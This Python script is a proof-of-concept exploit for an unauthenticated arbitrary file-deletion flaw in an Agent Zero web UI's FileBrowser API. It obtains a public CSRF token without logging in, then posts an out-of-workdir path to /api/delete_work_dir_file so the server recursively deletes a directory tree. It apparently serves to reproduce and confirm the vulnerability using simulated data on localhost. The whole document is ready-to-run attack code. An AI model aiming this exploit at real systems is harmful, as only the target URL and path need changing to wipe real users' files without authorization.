# -*- coding: utf-8 -*-
"""
exp_v4_delete.py -- V4 FileBrowser API unauthenticated arbitrary file deletion reproduction exp [real-payload edition]
================================================================
sink: helpers/file_browser.py:180 (os.remove)
      helpers/file_browser.py:182 (shutil.rmtree, recursive directory removal)
API:  POST /api/delete_work_dir_file
chain: DeleteWorkDirFile.process -> FileBrowser.delete_file -> _entry_path
      (only is_relative_to(C:\), effectively a no-op) -> os.remove / rmtree

Real payload: unauthenticated deletion of a real multi-file directory tree
outside the workdir (simulated user data) --
  builds MTF4_DATA/ (logs/app.log + db/data.db + config.ini, three real
  content files), deletes the whole tree through the unauthorized API
  (taking the shutil.rmtree recursive-deletion path), and verifies that the
  directory tree is completely gone -- the payload effect is exactly the
  effect described by the vulnerability: arbitrary file/directory deletion.

Usage:
    python exp_v4_delete.py
Environment variables:
    TARGET=http://127.0.0.1:5000
    A0_HOME=<agent-zero-main source root>
"""
import os
import shutil
import sys

import requests

TARGET = os.environ.get("TARGET", "http://127.0.0.1:5000")
A0_HOME = os.environ.get("A0_HOME", r"C:\agent-zero\agent-zero-main")
# Deletion target: the "user data" directory tree next to A0_HOME (outside the workdir)
DATA_ROOT = os.path.join(os.path.dirname(A0_HOME), "MTF4_DATA")
# FileBrowser API path is a drive-relative absolute path (base_dir=C:\)
BROWSER_BR = "/" + os.path.abspath(DATA_ROOT).replace("\\", "/").split(":", 1)[1].lstrip("/")
HTTP_TIMEOUT = int(os.environ.get("EXP_HTTP_TIMEOUT", "20"))

# Multi-file directory tree with real content (simulating user application data)
TREE = {
    os.path.join("logs", "app.log"):
        "2026-11-16 08:00:01 INFO  agent started\n"
        "2026-11-16 08:00:05 INFO  session attached\n"
        "2026-11-16 08:01:12 INFO  message processed\n",
    os.path.join("db", "data.db"):
        "SIMULATED-DB CONTENT: users=128 sessions=3421 messages=98210\n",
    "config.ini":
        "[app]\nmode=production\nworkdir=usr/workdir\n",
}


def build_tree():
    for rel, content in TREE.items():
        p = os.path.join(DATA_ROOT, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w", encoding="utf-8") as f:
            f.write(content)


def count_files():
    n = 0
    for _, _, files in os.walk(DATA_ROOT):
        n += len(files)
    return n


def main():
    # 1) Fresh session: no login, no credentials of any kind
    s = requests.Session()
    s.trust_env = False

    # 2) Public token endpoint (Origin header only)
    try:
        r = s.get(TARGET + "/api/csrf_token",
                  headers={"Origin": TARGET}, timeout=HTTP_TIMEOUT)
        r.raise_for_status()
        token = r.json()["token"]
    except Exception as exc:
        sys.exit("[!] Failed to obtain CSRF token: %s (start run_ui.py first)" % exc)

    # 3) Build the real directory tree (outside the workdir, simulated user data)
    if os.path.isdir(DATA_ROOT):
        shutil.rmtree(DATA_ROOT, ignore_errors=True)
    build_tree()
    print("=" * 72)
    print("[V4] FileBrowser API unauthenticated arbitrary file deletion [real payload: directory tree deletion]")
    print("=" * 72)
    print("sink: helpers/file_browser.py:180 os.remove / :182 shutil.rmtree")
    print("API:  POST /api/delete_work_dir_file (CSRF token + Origin, no authentication)")
    print("Target (real directory tree outside the workdir): %s" % BROWSER_BR)
    print("Built: %d files (%s)" % (count_files(), ", ".join(
        os.path.relpath(os.path.join(dp, f), DATA_ROOT)
        for dp, _, fs in os.walk(DATA_ROOT) for f in fs)))
    print("Before deletion: tree exists =", os.path.isdir(DATA_ROOT))
    print()

    # 4) Unauthorized deletion (whole tree)
    try:
        r = s.post(TARGET + "/api/delete_work_dir_file",
                   json={"path": BROWSER_BR, "currentPath": "/"},
                   headers={"Origin": TARGET, "X-CSRF-Token": token,
                            "Content-Type": "application/json"},
                   timeout=HTTP_TIMEOUT)
    except Exception as exc:
        sys.exit("[!] Request failed: %s" % exc)

    print("<<< HTTP %s | %s" % (r.status_code, r.text[:200]))
    gone = not os.path.exists(DATA_ROOT)
    print()
    print("After deletion: tree exists =", os.path.isdir(DATA_ROOT),
          "  remaining files =", count_files() if os.path.isdir(DATA_ROOT) else 0)
    print()
    print("[V4] Result:", "VULNERABLE -- unauthenticated recursive deletion of the real out-of-workdir directory tree (rmtree in effect)"
          if gone else "Deletion did not take effect (see the response above)")
    # Defensive cleanup
    shutil.rmtree(DATA_ROOT, ignore_errors=True)
    sys.exit(0 if gone else 3)


if __name__ == "__main__":
    main()
